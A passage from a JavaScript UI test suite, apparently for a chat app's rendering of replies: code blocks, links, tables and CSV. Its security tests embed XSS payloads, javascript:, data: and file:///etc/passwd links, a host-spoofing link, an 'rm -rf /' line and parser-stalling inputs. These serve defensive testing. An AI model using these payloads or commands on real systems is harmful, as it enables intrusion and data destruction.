'use strict';
// Batch B3 "Reading replies" (DEC-168..DEC-173): code blocks, inline code and links, tables, CSV, diagrams, math, ANSI, alerts, quotes and the
// safety of untrusted reply content. Positive and negative runs on the phone (and the tablet where the layout differs). Step functions run in the
// page and cannot close over this file, so data travels as the step's fourth element.
const { C, V } = require('../c.js');
const A = 'chat';
const BOTH = 'N';
const CHAT = ['go', '#/session/s01/chat'];
const ITEM = (id) => '.fam-tx-item[data-key="' + id + '"]';

/** Appends one assistant reply (or a user message) to s01, the session of p-atlas-web, which has src/app.ts and docs/. */
const SAY = (id, lines, type) => ['do', 'add the ' + (type || 'assistant') + ' record ' + id, (Fam, a) => {
  Fam.store.update('transcripts.s01', (list) => (list || []).concat([{ id: a.id, type: a.type, ts: Fam.clock.now(), text: a.text }]));
}, { id, text: lines.join('\n'), type: type || 'assistant' }];

/** Watches for anything a hostile reply might try: script (window.__pwned), a remote request (a blocked one is reported by the page policy). */
const GUARD = ['do', 'watch for scripts and remote requests', () => {
  window.__pwned = null;
  window.__blocked = [];
  document.addEventListener('securitypolicyviolation', (e) => window.__blocked.push(e.violatedDirective + ' ' + e.blockedURI));
}];
const UNHARMED = ['assert', 'no script of the reply ran, nothing remote was loaded, and no live element of it can load or run', (Fam, a) => {
  if (window.__pwned) return 'script ran: ' + window.__pwned;
  const remote = performance.getEntriesByType('resource').map((r) => r.name).filter((n) => !/^(file|data|blob):/.test(n));
  if (remote.length) return 'remote: ' + remote.join(', ');
  const root = document.querySelector(a);
  const bad = Array.from(root.querySelectorAll('*')).filter((el) => /^(script|iframe|object|embed|foreignObject)$/i.test(el.localName)
    || Array.from(el.attributes).some((at) => /^on/i.test(at.name) || (/(^|:)(href|src)$/i.test(at.name) && /^\s*(javascript|https?|vbscript|data:text)/i.test(at.value) && !(el.localName === 'a' && at.value === '#'))));
  return bad.length === 0 || bad.map((el) => el.outerHTML.slice(0, 120)).join(' | ');
}];

const CODE_30 = ['```ts src/app.ts'].concat(Array.from({ length: 30 }, (_, i) => 'const value' + i + ' = ' + i + ';'), ['```']);
const fold = (n) => ['```text'].concat(Array.from({ length: n }, (_, i) => 'row ' + (i + 1)), ['```']);
const drawio = (value, extra) => '<mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/><mxCell id="2" value="' + value + '" style="' + (extra || 'html=1') + '" vertex="1" parent="1"><mxGeometry x="0" y="0" width="160" height="60" as="geometry"/></mxCell></root></mxGraphModel>';
const scene = (elements, more) => JSON.stringify(Object.assign({ type: 'excalidraw', elements }, more));
const boxState = ['assert', 'every box of the reply finished: drawn, or showing its source', (Fam, a) => {
  const boxes = Array.from(document.querySelectorAll(a + ' .fam-pv'));
  return (boxes.length > 0 && boxes.every((b) => b.dataset.state !== 'loading')) || boxes.map((b) => b.dataset.format + ':' + b.dataset.state).join(', ');
}, null, { timeout: 8000 }];
const HOSTILE_MS = 2000;
/** Runs the named hostile cases one after another in the page and leaves their times on window.__times. */
const TIMED = (names) => ['do', 'time the renderers on 200 KB hostile inputs: ' + names.join(', '), (Fam, a) => {
  const N = 200000;
  const fill = (unit) => unit.repeat(Math.ceil(N / unit.length));
  const md = (text) => () => Fam.lib.chat.renderMarkdown(text, null, 's01');
  const fence = (lang, body) => md('```' + lang + '\n' + body + '\n```');
  const draw = (kind, source) => () => Fam.lib.system.reply.draw(kind, source, {});
  const xml = (cells) => '<mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/>' + cells + '</root></mxGraphModel>';
  const svgStyle = (css) => () => { const ns = 'http://www.w3.org/2000/svg'; const svg = document.createElementNS(ns, 'svg'); const el = document.createElementNS(ns, 'style'); el.textContent = css; svg.append(el); Fam.lib.system.reply.clean(svg); };
  const cases = {
    emphasis: md(fill('*a ')), brackets: md('['.repeat(N)), links: md(fill('[a](')), backticks: md(fill('`a ')), autolinkParens: md('see https://a.example/' + ')'.repeat(N)),
    hardBreak: md('a' + ' '.repeat(N) + 'b  \nc'), heading: md('# ' + ' '.repeat(N) + '\u2028'), tableRule: md('a|b\n' + ' '.repeat(N) + '-x'), fence: md('`'.repeat(N) + '\u2028'), list: md('- ' + ' '.repeat(N) + '\u2028'),
    mathDollar: md(fill('$a')), mathBlocks: md(fill('$$ x\n')), mathBrackets: md(fill('\\[\n') + 'x\\]'), quotes: md('>'.repeat(N)), alerts: md(fill('> [!NOTE]\n> a\n\n')),
    userQuotes: () => { Fam.lib.chat.createTranscript({ sessionId: 's01' }).sync([{ id: 'q', type: 'user', ts: 0, text: fill('> a\nb\n') }]); },
    html: fence('html', 'a.'.repeat(49000)), shell: fence('sh', '${'.repeat(49000)), ansi: fence('ansi', fill('\u001b[31mx')), ansiOpen: fence('ansi', fill('\u001b]')),
    paths: md(fill('src/app.ts ')), pathsDeep: md(fill('a/'.repeat(16000) + 'x.ts ')), pathsDistinct: md(Array.from({ length: 16000 }, (_, i) => 'd' + i + '/a.ts').join(' ')),
    csv: draw('csv', 'a\n"' + '""'.repeat(N / 2) + '"'), csvWide: draw('csv', ','.repeat(N / 2) + '\n' + 'a\n'.repeat(N / 4)), tsv: draw('tsv', '\t'.repeat(N)),
    formula: draw('math', fill('x+') + 'y'), braces: draw('math', '{'.repeat(N)),
    drawioLabel: draw('drawio', xml('<mxCell id="2" style="html=1" value="' + fill('&lt;') + '" vertex="1" parent="1"><mxGeometry width="80" height="40" as="geometry"/></mxCell>')), drawioBroken: draw('drawio', '<mxGraphModel>' + fill('<!--')),
    excalidraw: draw('excalidraw', JSON.stringify({ type: 'excalidraw', elements: [{ type: 'freedraw', x: 0, y: 0, width: 1, height: 1, points: Array.from({ length: 16000 }, (_, i) => [i, i % 7]) }] })),
    svg: draw('svg', '<svg' + ' '.repeat(N)), cleanCss: svgStyle(fill('url( ')), cleanImport: svgStyle(fill('@import url(')),
    mermaid: () => Fam.lib.files.mermaid.check('graph LR\n A' + ' '.repeat(N) + 'x'),
  };
  window.__times = null;
  (async () => {
    await Fam.lib.system.reply.loadScript('vendor/temml/temml.min.js');
    const times = {};
    for (const name of a) {
      const t0 = performance.now();
      try { await cases[name](); } catch (error) { /* an error is a valid answer to hostile input; its time counts */ }
      times[name] = Math.round(performance.now() - t0);
    }
    window.__times = times;
  })();
}, names];
const IN_TIME = ['assert', 'each is answered within ' + HOSTILE_MS + ' ms', (Fam, limit) => {
  if (!window.__times) return 'still running';
  const slow = Object.entries(window.__times).filter(([, ms]) => ms > limit);
  return slow.length === 0 || slow.map(([name, ms]) => name + ' ' + ms + ' ms').join(', ');
}, HOSTILE_MS, { timeout: 25000 }];
const settled = (id) => ['assert', boxState[1], boxState[2], ITEM(id), { timeout: 8000 }];

// One untrusted record of 4,000 to 64,000 characters each (the sizes at which the drawing before the fix took 0.7 s to 9 s, or ran out of memory).
const DRAW_MS = 600;
const DRAWN = (names) => ['do', 'draw each hostile record alone in the chat: ' + names.join(', '), (Fam, a) => {
  const fill = (unit, n) => unit.repeat(Math.floor(n / unit.length));
  const reply = (text) => ({ type: 'assistant', text });
  const digest = (items) => reply('```familiar-digest\n' + JSON.stringify({ v: 1, items }) + '\n```');
  const cases = {
    matrix: () => reply('$$\\begin{matrix}' + 'a&'.repeat(500) + 'a\\\\' + 'a\\\\'.repeat(500) + '\\end{matrix}$$'),
    macros: () => reply('$$\\def\\a{' + 'x'.repeat(250) + '}\\def\\b{' + '\\a'.repeat(20) + '}' + '\\b'.repeat(40) + '$$'),
    formulas: () => reply(fill('$a$ ', 64000)),
    longFormula: () => reply('$$' + fill('x+', 64000) + 'y$$'),
    numberedFence: () => reply('decided for you\n\nDecided for you\n1.' + ' '.repeat(64000) + '\u2028 familiar-digest'),
    openFence: () => reply('familiar-digest\n' + '`'.repeat(64000) + '\u2028'),
    hidden: () => digest([{ kind: 'question', id: 'q', text: fill('a\u200b', 32000), options: [{ label: fill('a\u200b', 32000) }] }]),
    mentions: () => ({ type: 'user', text: fill('@a ', 64000) }),
    diff: () => ({ type: 'diff', path: 'src/app.ts', diff: '@@ -1,1 +1,1 @@\n' + fill('+a\n', 64000) }),
    tasks: () => reply(fill('- [ ] a\n', 64000)),
    pictures: () => reply(fill('```svg\n<svg xmlns="http://www.w3.org/2000/svg" width="9" height="9"/>\n```\n', 64000)),
    codeLine: () => reply('```js\n' + fill('a.', 64000) + '\n```'),
    quotes: () => ({ type: 'user', text: fill('> a\nb\n', 64000) }),
    nestedRows: () => reply('$$\\begin{matrix}' + 'a&{\\\\}'.repeat(500) + 'a' + '\\\\'.repeat(450) + '\\end{matrix}$$'),
    leftRows: () => reply('$$\\begin{matrix}' + 'a&\\left.\\\\\\right.'.repeat(200) + 'a' + '\\\\'.repeat(200) + '\\end{matrix}$$'),
    macroCopies: () => reply('$$\\def\\d#1{' + '#1'.repeat(7) + '}\\d{\\d{\\d{' + fill('\\frac{x}{y}', 150) + '}}}$$'),
    doubling: () => reply('$$' + '\\mathllap{'.repeat(14) + 'x' + '}'.repeat(14) + '$$'),
    tableFormulas: () => reply(('|' + fill('$a$ ', 200) + '|' + fill('$a$ ', 200) + '|\n|-|-|\n|' + fill('$a$ ', 200) + '|' + fill('$a$ ', 200) + '|\n\n').repeat(39)),
    quadBracket: () => reply('$$\\begin{matrix}\\quad[' + 'a&'.repeat(999) + 'a]' + '\\\\'.repeat(999) + '\\end{matrix}$$'),
    cdArrows: () => reply('$$\\begin{CD}a' + ' @>>> a'.repeat(400) + '\\\\'.repeat(901) + '\\end{CD}$$'),
    tripled: () => reply('$$' + '\\cancelto{x}{'.repeat(5) + fill('\\frac{x}{y}', 180) + '}'.repeat(5) + '$$'),
  };
  window.__drawn = null;
  (async () => {
    await Fam.lib.system.reply.loadScript('vendor/temml/temml.min.js');
    const tick = () => new Promise((r) => setTimeout(r, 0));
    const out = {};
    for (const name of a) {
      Fam.store.set('transcripts.s01', []);
      await tick();
      const t0 = performance.now();
      Fam.store.set('transcripts.s01', [Object.assign({ id: 'h-' + name, ts: Fam.clock.now() }, cases[name]())]);
      document.body.offsetHeight;
      await tick();
      document.body.offsetHeight;
      out[name] = { ms: Math.round(performance.now() - t0), elements: document.querySelector('.fam-tx-list').getElementsByTagName('*').length };
    }
    window.__drawn = out;
  })();
}, names];
const DRAWN_IN_TIME = ['assert', 'each is on screen within ' + DRAW_MS + ' ms and as at most 10,000 elements', (Fam, limit) => {
  if (!window.__drawn) return 'still running';
  const bad = Object.entries(window.__drawn).filter(([, d]) => d.ms > limit || d.elements > 10000);
  return bad.length === 0 || bad.map(([name, d]) => name + ' ' + d.ms + ' ms, ' + d.elements + ' elements').join('; ');
}, DRAW_MS, { timeout: 25000 }];

/** Typesets each formula of `make()`'s `yes` and `no` lists on its own and times it. */
const TYPESET = (title, make) => ['do', 'typeset ' + title, (Fam, [source, limit]) => {
  const lists = new Function('return (' + source + ')();')();
  window.__typeset = null;
  (async () => {
    const wrong = [];
    for (const [kind, list] of Object.entries(lists)) {
      for (const [name, tex] of Object.entries(list)) {
        const t0 = performance.now();
        let drawn = true;
        try { await Fam.lib.system.reply.draw('math', '$$' + tex + '$$', {}); } catch (error) { drawn = false; }
        const ms = Math.round(performance.now() - t0);
        if (drawn !== (kind === 'yes') || ms > limit) wrong.push(name + (drawn ? ' typeset' : ' refused') + ' in ' + ms + ' ms');
      }
    }
    window.__typeset = wrong;
  })();
}, [make.toString(), DRAW_MS]];
const TYPESET_OK = ['assert', 'each is typeset or refused as expected, within the time', () => {
  if (!window.__typeset) return 'still running';
  return window.__typeset.length === 0 || window.__typeset.join('; ');
}, null, { timeout: 25000 }];

/** Presses every "Show more" in the reply, page after page, until none is left. */
const ALL_PAGES = ['do', 'press "Show more" until nothing is left', () => {
  const next = () => Array.from(document.querySelectorAll('.fam-tx-list .fam-tx-trunc > button, .fam-tx-list .fam-tx-tbl__cols, .fam-tx-list .dig-page'))
    .find((b) => !b.hidden);
  for (let b = next(), i = 0; b && i < 200; b = next(), i += 1) b.click();
}];
const ALONE = (title, make, arg) => ['do', title, (Fam, a) => {
  const record = new Function('a', 'return (' + a.make + ')(a.arg);')(a);
  Fam.store.set('transcripts.s01', [Object.assign({ id: 'p', type: 'assistant', ts: Fam.clock.now() }, record)]);
}, { make: make.toString(), arg }];

module.exports = [
  // ---------------------------------------------------------------- code blocks
  C('RD-01', A, 'B3 code blocks: a header with the file name (a link, the file exists) or the language, Copy, Wrap and Open; Copy takes the source; Wrap switches soft wrap', ['US-198'], ['SC-15'], BOTH, [
    CHAT, SAY('rd01', ['```ts src/app.ts', 'const a = "' + 'x'.repeat(200) + '";', '```', '', '```python', 'print(1)', '```']),
    ['assert', 'the header names the file as a link, the second block names its language, three buttons with names', (Fam, a) => {
      const blocks = document.querySelectorAll(a + ' .fam-cb');
      const name = blocks[0].querySelector('.fam-cb__name');
      const buttons = Array.from(blocks[0].querySelectorAll('.fam-cb__head button')).map((b) => b.getAttribute('aria-label'));
      return (name.textContent === 'src/app.ts' && !!name.querySelector('.fam-tx-plink') && blocks[1].querySelector('.fam-cb__name').textContent === 'python'
        && JSON.stringify(buttons) === JSON.stringify(['Copy code', 'Wrap long lines', 'Open in code viewer'])) || name.textContent + ' | ' + buttons.join(',');
    }, ITEM('rd01')],
    ['assert', 'wrap is on: the long line stays inside the block; off: the block scrolls sideways; the page never does', (Fam, a) => {
      const block = document.querySelector(a + ' .fam-cb'); const pre = block.querySelector('pre'); const toggle = block.querySelector('[aria-label="Wrap long lines"]');
      const wrapped = pre.scrollWidth <= pre.clientWidth + 1 && toggle.getAttribute('aria-pressed') === 'true';
      toggle.click();
      const scrolls = pre.scrollWidth > pre.clientWidth + 100 && toggle.getAttribute('aria-pressed') === 'false';
      const app = document.getElementById('fam-app');
      return (wrapped && scrolls && app.scrollWidth <= app.clientWidth + 1) || [wrapped, scrolls].join(' ');
    }, ITEM('rd01')],
    ['do', 'stub the clipboard and press Copy', (Fam, a) => { window.__copied = null; Object.defineProperty(navigator, 'clipboard', { configurable: true, value: { writeText: (t) => { window.__copied = t; return Promise.resolve(); } } }); document.querySelectorAll(a + ' [aria-label="Copy code"]')[1].click(); }, ITEM('rd01')],
    ['assert', 'the clipboard holds the source only', () => window.__copied === 'print(1)' || JSON.stringify(window.__copied)]]),
  C('RD-02', A, 'B3 code blocks, DEC-191: every line shows, 21 and 130 lines as 20, with no "Show more"; the header stays in view while the block scrolls; code is never bold or larger than the text', ['US-198'], ['SC-15'], BOTH, [
    CHAT, SAY('rd02a', fold(21)), SAY('rd02b', fold(130)),
    ['assert', 'all lines are there and nothing folds', (Fam, a) => {
      const of = (key) => document.querySelector('.fam-tx-item[data-key="' + key + '"] .fam-cb'); const count = (key) => of(key).querySelector('code').textContent.split('\n').length;
      return (count('rd02a') === 21 && count('rd02b') === 130 && ![of('rd02a'), of('rd02b')].some((f) => /Show (more|less|all)/.test(f.innerText))) || [count('rd02a'), count('rd02b')].join();
    }],
    SAY('rd02c', ['## Heading with `code` and **bold `code`**', ''].concat(CODE_30, ...Array.from({ length: 60 }, (_, i) => ['', 'Paragraph ' + (i + 1) + ' after the block.']))),
    ['do', 'scroll into the middle of it', (Fam, a) => {
      const root = document.querySelector(a); const sc = root.closest('.fam-body'); const fig = root.querySelector('.fam-cb');
      sc.scrollTop += fig.getBoundingClientRect().top - Fam.lib.chat.overlays.band(sc).top + 300 * Fam.device.scale();
    }, ITEM('rd02c')],
    ['assert', 'the header is still inside the visible band, above the lines, and the block is not', (Fam, a) => {
      const root = document.querySelector(a); const sc = root.closest('.fam-body'); const band = Fam.lib.chat.overlays.band(sc);
      const head = root.querySelector('.fam-cb__head').getBoundingClientRect(); const fig = root.querySelector('.fam-cb').getBoundingClientRect();
      const hit = document.elementFromPoint(head.left + head.width / 2, head.top + head.height / 2);
      return (fig.top < band.top - 100 && head.top >= band.top - 2 && head.top < band.top + 120 * Fam.device.scale() && !!hit && !!hit.closest('.fam-cb__head')) || [Math.round(fig.top), Math.round(head.top), Math.round(band.top), hit && hit.className].join(' ');
    }, ITEM('rd02c')],
    ['assert', 'monospace is weight 400 and no larger than the text everywhere, heading and bold included', (Fam, a) => {
      const root = document.querySelector(a); const body = parseFloat(getComputedStyle(root.querySelector('.fam-tx-p')).fontSize);
      const bad = Array.from(root.querySelectorAll('.fam-tx-ic, .fam-cb, .fam-cb *')).filter((el) => { const s = getComputedStyle(el); return el.textContent && (Number(s.fontWeight) > 400 || parseFloat(s.fontSize) > body + 0.01); });
      return bad.length === 0 || bad.map((el) => el.className + ' ' + getComputedStyle(el).fontWeight + ' ' + getComputedStyle(el).fontSize).slice(0, 4).join(', ');
    }, ITEM('rd02c')]]),
  C('RD-03', A, 'B3 code blocks: Open shows the block in the code viewer; HTML, JavaScript, Go, Python, Bash and text are source only: no picture, no preview box, nothing runs', ['US-198'], ['SC-15', 'SC-103'], BOTH, [
    CHAT, GUARD, SAY('rd03', ['```html', '<img src=x onerror="window.__pwned=1"><script>window.__pwned=2</script>', '```', '```js', 'window.__pwned = 3', '```', '```go', 'package main', '```', '```bash', 'rm -rf /', '```', '```txt', '<svg onload="window.__pwned=4">', '```']),
    ['assert', 'five source blocks, no preview box, no image element', (Fam, a) => (document.querySelectorAll(a + ' .fam-cb').length === 5 && !document.querySelector(a + ' .fam-pv') && !document.querySelector(a + ' img')) || document.querySelector(a).innerHTML.slice(0, 200), ITEM('rd03')],
    UNHARMED.concat(ITEM('rd03')),
    ['do', 'open the first block in the viewer', (Fam, a) => { document.querySelector(a + ' [aria-label="Open in code viewer"]').click(); }, ITEM('rd03')],
    ['see', 'onerror'],
    ['assert', 'the viewer is the code viewer with the source as text; nothing of it became an element', () => {
      const root = document.querySelector('[data-screen="SC-103"]');
      return (!!root && root.querySelector('.files-viewer').dataset.viewer === 'code' && root.querySelector('.files-viewer').getBoundingClientRect().height > 300 && /<script>/.test(root.innerText) && !root.querySelector('img') && !window.__pwned) || (root && root.innerHTML.slice(0, 200));
    }],
    ['tap', 'Close'], ['assert', 'the viewer is gone', () => !document.querySelector('[data-screen="SC-103"]') || 'open']]),

  // ---------------------------------------------------------------- inline code and links
  C('RD-04', A, 'B3 links: an existing path (inline code, plain text, inside code, a link target) is a link; a missing one and words like and/or or v1.2.3 are not; nothing opens on render; the three looks differ', ['US-199'], ['SC-15', 'SC-31'], BOTH, [
    CHAT, SAY('rd04', ['Inline `src/app.ts`, plain docs/architecture.md, [the guide](docs/architecture.md), https://example.test/a.', '', 'Missing `src/nope.ts`, docs/nothing.md, [gone](docs/gone.md), and/or, v1.2.3, `npm test`.', '', '```sh', 'cat src/app.ts # and src/nope.ts', '```']),
    ['assert', 'exactly the existing paths are links', (Fam, a) => {
      const links = Array.from(document.querySelectorAll(a + ' .fam-tx-path, ' + a + ' .fam-tx-plink')).map((e) => e.getAttribute('aria-label'));
      const want = ['Open src/app.ts', 'Open docs/architecture.md', 'Open docs/architecture.md', 'Open src/app.ts'];
      return JSON.stringify(links) === JSON.stringify(want) || links.join(' | ');
    }, ITEM('rd04')],
    ['assert', 'the missing ones stay code or text; the link to a missing file reads as blocked', (Fam, a) => {
      const codes = Array.from(document.querySelectorAll(a + ' .fam-tx-ic')).map((e) => e.textContent);
      return (JSON.stringify(codes) === JSON.stringify(['src/nope.ts', 'npm test']) && /docs\/gone\.md, link blocked/.test(document.querySelector(a).textContent)) || codes.join();
    }, ITEM('rd04')],
    ['assert', 'nothing opened on render: the chat is still the route and no dialog is up', (Fam, a, X) => (/session\/s01\/chat$/.test(location.hash) && !X.modalRoot() && !document.querySelector('[data-screen="SC-31"]')) || location.hash],
    ['assert', 'inline code: own colour on a tint, no underline; path: dotted underline; web: solid underline and an arrow; none bold', (Fam, a) => {
      const s = (q) => getComputedStyle(document.querySelector(a + ' ' + q));
      const ic = s('.fam-tx-ic'); const path = s('.fam-tx-path__text'); const web = s('.fam-tx-link'); const pathColor = s('.fam-tx-path').color;
      const arrow = getComputedStyle(document.querySelector(a + ' .fam-tx-link'), '::after').content;
      const colours = new Set([ic.color, pathColor, web.color, s('.fam-tx-p').color]);
      return (colours.size === 4 && ic.backgroundColor !== 'rgba(0, 0, 0, 0)' && ic.textDecorationLine === 'none' && path.textDecorationStyle === 'dotted' && web.textDecorationStyle === 'solid' && arrow.length > 2 && ic.fontWeight === '400')
        || [ic.color, pathColor, web.color, path.textDecorationStyle, web.textDecorationStyle, arrow].join(' ');
    }, ITEM('rd04')],
    ['tap', '=Open docs/architecture.md'], ['see', 'Architecture']]),
  C('RD-05', A, 'B3 links: a tap checks again: a file removed after the reply was drawn says "File not found on Studio desktop." and does not open', ['US-199'], ['SC-15'], BOTH, [
    CHAT, SAY('rd05', ['See `src/app.ts`.']),
    ['do', 'the file is removed on the computer after the reply was drawn', (Fam) => { const real = Fam.lib.files.stat; Fam.lib.files.stat = (c, p) => (/\/src\/app\.ts$/.test(p) ? null : real(c, p)); }],
    ['do', 'tap the link', (Fam, a) => { document.querySelector(a + ' .fam-tx-path').click(); }, ITEM('rd05')],
    ['see', 'File not found on'],
    ['assert', 'no viewer opened', () => !document.querySelector('[data-screen="SC-31"]') || 'viewer opened']]),
  C('RD-06', A, 'B3 web links: a tap shows a sheet with the real host and "Open in browser"; a user name before the host and an IDN are named; hidden characters are shown; blocked schemes are text', ['US-199'], ['SC-15'], BOTH, [
    CHAT, SAY('rd06', ['[docs.example.test](https://bank.example.test@evil.example.test/login) and https://xn--exmple-4nf.test/ and [bidi](https://example.test/a‮gpj.exe)', '', '[x](javascript:window.__pwned=1) [y](data:text/html,<script>) [z](file:///etc/passwd) [w](vbscript:x)']),
    ['assert', 'the four blocked schemes are struck-through text, not links', (Fam, a) => (document.querySelectorAll(a + ' .fam-tx-unsafe').length === 4 && document.querySelectorAll(a + ' .fam-tx-link').length === 3) || document.querySelectorAll(a + ' .fam-tx-unsafe').length + ' blocked', ITEM('rd06')],
    ['do', 'tap the link whose label pretends to be another host', (Fam, a) => { document.querySelectorAll(a + ' .fam-tx-link')[0].click(); }, ITEM('rd06')],
    ['see', 'Open in browser?'],
    ['assert', 'the sheet names the real host and warns about the user name; no toast, no navigation', (Fam, a, X) => {
      const t = X.modalRoot().innerText;
      return (X.modalRoot().querySelector('.fam-web__host').textContent === 'evil.example.test' && /user name before the host/.test(t) && !!X.find('Open in browser') && !!X.find('Cancel')) || t;
    }],
    ['tap', 'Cancel'], ['assert', 'closed without opening', (Fam, a, X) => (!X.modalRoot() && !X.sees('would open')) || 'still open'],
    ['do', 'tap the IDN link', (Fam, a) => { document.querySelectorAll(a + ' .fam-tx-link')[1].click(); }, ITEM('rd06')],
    ['see', 'Internationalised domain name'], ['tap', 'Cancel'],
    ['do', 'tap the link with a right-to-left override', (Fam, a) => { document.querySelectorAll(a + ' .fam-tx-link')[2].click(); }, ITEM('rd06')],
    ['assert', 'the override is visible as text and encoded in the address', (Fam, a, X) => { const t = X.modalRoot().innerText; return (/U\+202E/.test(t) && /%E2%80%AE/i.test(t) && t.indexOf('‮') < 0) || t; }],
    ['tap', 'Open in browser'], ['see', 'It would open example.test']]),
  C('RD-07', A, 'B3 links: a long press (or right click) on a path offers Open, Copy and Show in folder; on a web address Open and Copy; Show in folder opens Files', ['US-199'], ['SC-15', 'SC-29'], BOTH, [
    CHAT, SAY('rd07', ['Read `docs/architecture.md` and https://example.test/a']),
    ['do', 'long-press the path', (Fam, a) => { document.querySelector(a + ' .fam-tx-path').dispatchEvent(new MouseEvent('contextmenu', { bubbles: true, cancelable: true, clientX: 100, clientY: 300 })); }, ITEM('rd07')],
    ['assert', 'Open, Copy, Show in folder', (Fam, a, X) => { const items = Array.from(X.modalRoot().querySelectorAll('[role^="menuitem"]')).map((e) => e.innerText.trim()); return JSON.stringify(items) === JSON.stringify(['Open', 'Copy', 'Show in folder']) || items.join(); }],
    ['press', 'Escape'],
    ['do', 'long-press the address', (Fam, a) => { document.querySelector(a + ' .fam-tx-link').dispatchEvent(new MouseEvent('contextmenu', { bubbles: true, cancelable: true, clientX: 100, clientY: 300 })); }, ITEM('rd07')],
    ['assert', 'Open and Copy only', (Fam, a, X) => { const items = Array.from(X.modalRoot().querySelectorAll('[role^="menuitem"]')).map((e) => e.innerText.trim()); return JSON.stringify(items) === JSON.stringify(['Open', 'Copy']) || items.join(); }],
    ['press', 'Escape'],
    ['do', 'long-press the path again', (Fam, a) => { document.querySelector(a + ' .fam-tx-path').dispatchEvent(new MouseEvent('contextmenu', { bubbles: true, cancelable: true, clientX: 100, clientY: 300 })); }, ITEM('rd07')],
    ['tap', 'Show in folder'], ['see', 'architecture.md'],
    ['assert', 'Files is open on the folder', () => !!document.querySelector('[data-screen="SC-29"]') || 'no explorer']]),
  C('RD-08', A, 'B3 large items: "Open" shows the item in the phone viewer, paged; no "on the computer" notice', ['US-200'], ['SC-15', 'SC-103'], BOTH, [
    CHAT, ['do', 'add a 1.2 MB item', (Fam) => { Fam.store.update('transcripts.s01', (l) => l.concat([{ id: 'rd08', type: 'large', ts: Fam.clock.now(), text: 'Large output', bytes: 1258291, preview: 'first lines of a very large output' }])); }],
    ['tap', '=Open'], ['see', 'first lines of a very large output'], ['notsee', 'on the computer'],
    ['assert', 'the viewer pages it: few rows in the page, many lines behind', () => {
      const root = document.querySelector('[data-screen="SC-103"]'); const rows = root ? root.querySelectorAll('*').length : 0;
      return (rows > 0 && rows < 2000) || 'elements ' + rows;
    }], ['tap', 'Close']]),

  // ---------------------------------------------------------------- tables, CSV
  C('RD-09', A, 'B3 tables, DEC-191: cells wrap instead of scrolling; without the Markdown saying so numbers and amounts align right, dates and versions are centred and text is left; Copy as Markdown stays', ['US-201'], ['SC-15'], ['phone'], [
    CHAT, SAY('rd09', ['| Item | Price | Total | Released | Version | Note |', '|---|---|---|---|---|---|', '| Alpha | $1,200.50 | 3 | 2026-12-22 | 1.2.3 | a short note that has to wrap somewhere |', '| Beta | Rp 10.000 | 12 % | 2026-11-01 | 2.0.1 | - |', '', '| A | B | C |', '|---|---|---|', '| one two three four five six seven eight nine | 12 | ok |']),
    ['assert', 'Price and Total are right, the dates and versions centred, names and notes left; every header is centred', (Fam, a) => {
      const t = document.querySelector(a + ' table'); const of = (cells) => Array.from(cells).map((c) => c.dataset.align || 'left').join();
      const body = of(t.querySelectorAll('tbody tr:first-child td')); const head = of(t.querySelectorAll('thead th'));
      return (body === 'left,right,right,center,center,left' && head === Array(6).fill('center').join()) || head + ' / ' + body;
    }, ITEM('rd09')],
    ['assert', 'every column is at least 6 characters wide, so short words stay whole', (Fam, a) => {
      const narrow = Array.from(document.querySelectorAll(a + ' .fam-tx-cell')).filter((c) => { const probe = document.createElement('div'); probe.style.width = '6ch'; c.append(probe); const min = probe.offsetWidth; probe.remove(); return c.offsetWidth < min - 1; });
      return narrow.length === 0 || narrow.map((c) => c.textContent + ' ' + c.offsetWidth).join(', ');
    }, ITEM('rd09')],
    ['assert', 'the three-column table wraps to the phone: it scrolls sideways only if three 6-character columns are wider than the pane (200 % text)', (Fam, a) => {
      const wrap = document.querySelectorAll(a + ' .fam-tx-table-wrap')[1];
      const minimum = Array.from(wrap.querySelectorAll('th')).reduce((sum, th) => { const s = getComputedStyle(th); return sum + parseFloat(getComputedStyle(th.firstElementChild).minWidth) + parseFloat(s.paddingLeft) + parseFloat(s.paddingRight); }, 0);
      const fits = minimum <= wrap.clientWidth;
      return (fits ? wrap.scrollWidth <= wrap.clientWidth + 1 : wrap.scrollWidth <= Math.ceil(minimum) + 8) || wrap.scrollWidth + ' > ' + wrap.clientWidth + ', minimum ' + Math.round(minimum);
    }, ITEM('rd09')],
    ['do', 'open the copy menu of the first table', (Fam, a) => { document.querySelector(a + ' [aria-label="Copy table"]').click(); }, ITEM('rd09')],
    ['see', 'Copy as Markdown']]),
  C('RD-10', A, 'B3 CSV and TSV fences are tables (quotes, line breaks, Unicode), cells are plain text; a broken file shows its source; huge input is paged', ['US-201'], ['SC-15'], BOTH, [
    CHAT, GUARD, SAY('rd10', ['```csv', 'name,note,price', '"Apple, red","line one', 'line two",5', '"say ""hi""",**bold** <img src=x onerror=window.__pwned=1>,1200', 'café 🍎,[x](javascript:alert(1)),7', '```', '', '```tsv', 'a\tb', '1\t2', '```', '', '```csv', 'a,b', '"never closed,1', '```']),
    settled('rd10'),
    ['assert', 'the CSV table has 3 rows with the quoted comma, the two lines, plain markup and a right-aligned price', (Fam, a) => {
      const t = document.querySelectorAll(a + ' table')[0]; const cells = Array.from(t.querySelectorAll('tbody td')).map((c) => c.textContent);
      return (cells.length === 9 && cells[0] === 'Apple, red' && cells[1] === 'line one\nline two' && cells[3] === 'say "hi"' && /^\*\*bold\*\* <img/.test(cells[4]) && cells[6] === 'café 🍎'
        && !t.querySelector('strong, img, a, button') && t.querySelector('tbody td:last-child').dataset.align === 'right' && t.querySelector('thead th:last-child').dataset.align === 'center') || JSON.stringify(cells);
    }, ITEM('rd10')],
    ['assert', 'the TSV is a table, the unclosed quote shows the source with a table error', (Fam, a) => {
      const boxes = document.querySelectorAll(a + ' .fam-pv');
      return (boxes[1].dataset.state === 'preview' && boxes[1].querySelectorAll('tbody td').length === 2 && boxes[2].dataset.state === 'error' && /^Table error: /.test(boxes[2].querySelector('.fam-pv__error').textContent) && !boxes[2].querySelector('.fam-pv__source').hidden) || boxes[2].dataset.state;
    }, ITEM('rd10')],
    UNHARMED.concat(ITEM('rd10')),
    ['do', 'add a CSV of 100,000 rows', (Fam) => { const rows = ['id,value']; for (let i = 0; i < 100000; i += 1) rows.push(i + ',v' + i); const t0 = performance.now(); Fam.store.update('transcripts.s01', (l) => l.concat([{ id: 'rd10b', type: 'assistant', ts: Fam.clock.now(), text: '```csv\n' + rows.join('\n') + '\n```' }])); window.__csvMs = performance.now() - t0; }],
